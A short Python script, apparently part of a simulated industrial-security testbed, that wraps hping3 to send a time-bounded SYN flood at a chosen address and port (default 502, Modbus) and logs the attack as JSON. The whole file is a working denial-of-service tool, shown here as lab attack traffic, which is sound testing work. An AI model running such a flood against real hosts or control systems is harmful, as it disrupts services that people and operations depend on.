#!/usr/bin/env python3
"""Bounded denial of service FROM THE ATTACKER CONTAINER.

SIMULATED containerized testbed, internal zone without Internet access. Thin wrapper around the public
`hping3` tool with a fixed duration and rate.
"""
from __future__ import annotations

import argparse
import json
import subprocess
from datetime import datetime, timezone

INTERVAL_US = 1000


def trace(**kw) -> None:
    kw = {"ts": datetime.now(timezone.utc).isoformat(timespec="milliseconds")
          .replace("+00:00", "Z"), "poste": "atk", **kw}
    print(json.dumps(kw, ensure_ascii=False), flush=True)


def main() -> None:
    a = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    a.add_argument("--cible", required=True, help="adresse du banc visée")
    a.add_argument("--port", type=int, default=502)
    a.add_argument("--duree", type=float, default=20.0, help="durée bornée, en secondes")
    o = a.parse_args()

    paquets = max(1, int(o.duree * 1_000_000 / INTERVAL_US))
    cmd = ["hping3", "-S", "-p", str(o.port), "-i", f"u{INTERVAL_US}", "-c", str(paquets),
           "--quiet", o.cible]
    r = subprocess.run(cmd, capture_output=True, text=True, timeout=o.duree + 60)
    ok = r.returncode == 0
    trace(action="deni_de_service", cible=o.cible, port=o.port, duration_s=o.duree,
          paquets=paquets, source="hote_non_autorise",
          resultat="ok" if ok else "erreur",
          detail=None if ok else (r.stderr or r.stdout).strip()[-200:])
    if not ok:
        raise SystemExit(5)


if __name__ == "__main__":
    main()
